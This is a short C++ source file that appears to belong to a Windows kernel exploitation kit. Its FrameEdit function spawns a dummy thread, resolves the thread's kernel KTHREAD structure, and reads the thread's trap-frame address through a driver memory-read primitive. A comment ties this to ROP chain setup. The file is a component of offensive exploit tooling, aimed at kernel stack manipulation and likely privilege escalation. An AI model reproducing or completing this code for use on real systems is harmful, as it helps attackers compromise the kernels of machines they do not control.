#include "kit.h"

void Kit::FrameEdit() {
   //this is the exact same as the rop chain setup for the begining. 
    printf("Entering frame editing , spawning dummy thread.\n");

    HANDLE getthreadHandle = createdummyThread();
    printf("Thread handle: %llx\n", (UINT64)getthreadHandle); //compiler needs to shut it idc ab no stupid warning

    DWORD tid = GetThreadId(getthreadHandle);
    if (getthreadHandle == (HANDLE)-1)
    {
        printf("[-] Error! Couldn't create the \"dummy thread\". Error: 0x%lx\n", GetLastError());
        return;
    }
    printf("[+] Created the \"dummy thread\"!\n");

    Sleep(50);

    UINT64 kthread = tidfinder(tid);
    printf("tid found (same as kthread/ethread struct here): %llx\n", kthread);

    UINT64 frameaddr;
    driver.Read(&frameaddr, kthread + offsets.KT_TrapFrame, 0x8);
    printf("stack frame found at: %llx\n", frameaddr);

    getchar(); //for debugging and not killing my thread
    ResumeThread(getthreadHandle);
    printf("thread ended and it worked :) \n");
}